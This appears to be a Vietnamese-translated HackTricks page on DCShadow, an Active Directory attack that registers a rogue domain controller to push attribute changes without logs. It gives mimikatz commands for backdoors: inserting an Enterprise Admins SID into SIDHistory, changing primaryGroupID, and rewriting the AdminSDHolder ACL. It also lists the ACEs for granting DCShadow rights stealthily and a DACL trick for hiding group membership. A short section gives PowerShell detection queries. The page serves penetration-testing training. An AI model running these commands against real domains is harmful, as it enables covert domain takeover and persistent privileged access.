# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

Nó đăng ký một **Bộ điều khiển miền mới** trong AD và dùng nó để **đẩy các thuộc tính** (SIDHistory, SPN...) lên các đối tượng được chỉ định **mà không** để lại bất kỳ **nhật ký** nào về các **thay đổi**. Bạn **cần quyền DA** và phải ở trong **miền gốc**.\
Lưu ý rằng nếu bạn dùng dữ liệu sai, các nhật ký khá xấu sẽ xuất hiện.<sup>[[2]](#references)</sup>

Để thực hiện cuộc tấn công, bạn cần 2 phiên bản mimikatz. Một phiên bản sẽ khởi chạy các máy chủ RPC với quyền SYSTEM (bạn cần chỉ định tại đây những thay đổi muốn thực hiện), còn phiên bản kia sẽ được dùng để đẩy các giá trị:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Lưu ý rằng **`elevate::token`** sẽ không hoạt động trong phiên `mimikatz1` vì lệnh đó nâng quyền của luồng, trong khi chúng ta cần nâng **quyền của tiến trình**.\
Bạn cũng có thể chọn đối tượng "LDAP": `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Bạn có thể đẩy các thay đổi bằng tài khoản DA hoặc bằng một người dùng có các quyền tối thiểu sau:

- Trên **đối tượng miền**:
  - _DS-Install-Replica_ (Thêm/Xóa bản sao trong miền)
  - _DS-Replication-Manage-Topology_ (Quản lý cấu trúc liên kết sao chép)
  - _DS-Replication-Synchronize_ (Đồng bộ hóa sao chép)
- Trên **đối tượng Sites** (và các đối tượng con) trong **bộ chứa Configuration**:
  - _CreateChild và DeleteChild_
- Trên đối tượng của **máy tính được đăng ký làm DC**:
  - _WriteProperty_ (không phải Write)
- Trên **đối tượng mục tiêu**:
  - _WriteProperty_ (không phải Write)

Bạn có thể dùng [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) để cấp các quyền này cho một người dùng không có đặc quyền (lưu ý rằng thao tác này sẽ để lại một số nhật ký). Việc này hạn chế hơn nhiều so với việc có quyền DA.\
Ví dụ: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Điều này có nghĩa là tên người dùng _**student1**_ khi đăng nhập trên máy _**mcorp-student1**_ có quyền DCShadow trên đối tượng _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Dùng DCShadow để tạo cửa hậu

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Lạm dụng nhóm chính, khoảng trống trong việc liệt kê và phát hiện

- `primaryGroupID` là thuộc tính riêng biệt với danh sách nhóm `member`. DCShadow/DSInternals có thể ghi trực tiếp thuộc tính này (ví dụ: đặt `primaryGroupID=512` cho **Domain Admins**) mà không cần LSASS trên máy chủ thực thi, nhưng AD vẫn **chuyển** người dùng: việc thay đổi PGID luôn xóa tư cách thành viên khỏi nhóm chính trước đó (hành vi tương tự với mọi nhóm đích), vì vậy bạn không thể giữ tư cách thành viên trong nhóm chính cũ.<sup>[[1]](#references)</sup>
- Các công cụ mặc định ngăn việc xóa người dùng khỏi nhóm chính hiện tại của họ (`ADUC`, `Remove-ADGroupMember`), vì vậy việc thay đổi PGID thường đòi hỏi phải ghi trực tiếp vào thư mục (DCShadow/`Set-ADDBPrimaryGroup`).
- Việc báo cáo tư cách thành viên không nhất quán:
  - **Bao gồm** thành viên được suy ra từ nhóm chính: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - **Bỏ qua** thành viên được suy ra từ nhóm chính: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit khi kiểm tra `member`, `Get-ADUser <user> -Properties memberOf`.
- Các bước kiểm tra đệ quy có thể bỏ sót thành viên nhóm chính nếu **bản thân nhóm chính nằm trong một nhóm lồng nhau** (ví dụ: PGID của người dùng trỏ đến một nhóm lồng bên trong Domain Admins); `Get-ADGroupMember -Recursive` hoặc các bộ lọc đệ quy LDAP sẽ không trả về người dùng đó trừ khi việc đệ quy có phân giải rõ ràng các nhóm chính.
- Thủ thuật DACL: kẻ tấn công có thể **từ chối quyền ReadProperty** trên `primaryGroupID` của người dùng (hoặc trên thuộc tính nhóm `member` đối với các nhóm không được AdminSDHolder bảo vệ), che giấu tư cách thành viên thực tế khỏi hầu hết truy vấn PowerShell; `net group` vẫn sẽ phân giải được tư cách thành viên. Các nhóm được AdminSDHolder bảo vệ sẽ đặt lại những quyền từ chối này.

Ví dụ về phát hiện/giám sát:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Đối chiếu các nhóm có đặc quyền bằng cách so sánh kết quả `Get-ADGroupMember` với `Get-ADGroup -Properties member` hoặc ADSI Edit để phát hiện những điểm không khớp do `primaryGroupID` hoặc các thuộc tính ẩn gây ra.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - Cấp quyền DCShadow bằng DCShadow (không có nhật ký quyền bị sửa đổi)

Chúng ta cần thêm các ACE sau với SID của người dùng ở cuối:<sup>[[2]](#references)</sup>

- Trên đối tượng miền:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Trên đối tượng máy tính của kẻ tấn công: `(A;;WP;;;UserSID)`
- Trên đối tượng người dùng mục tiêu: `(A;;WP;;;UserSID)`
- Trên đối tượng Sites trong vùng chứa Configuration: `(A;CI;CCDC;;;UserSID)`

Để lấy ACE hiện tại của một đối tượng: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

Trong trường hợp này, bạn cần thực hiện **nhiều thay đổi**, không chỉ một. Trong **phiên mimikatz1** (máy chủ RPC), hãy dùng tham số **`/stack` cho từng thay đổi**. Sau đó, bạn chỉ cần **`/push`** một lần để áp dụng tất cả thay đổi đã xếp chồng từ máy chủ giả mạo.

[**Tìm hiểu thêm về DCShadow trên ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [TrustedSec - Những khám phá về hành vi, báo cáo và khai thác Primary Group](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Bài viết về DCShadow trên ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
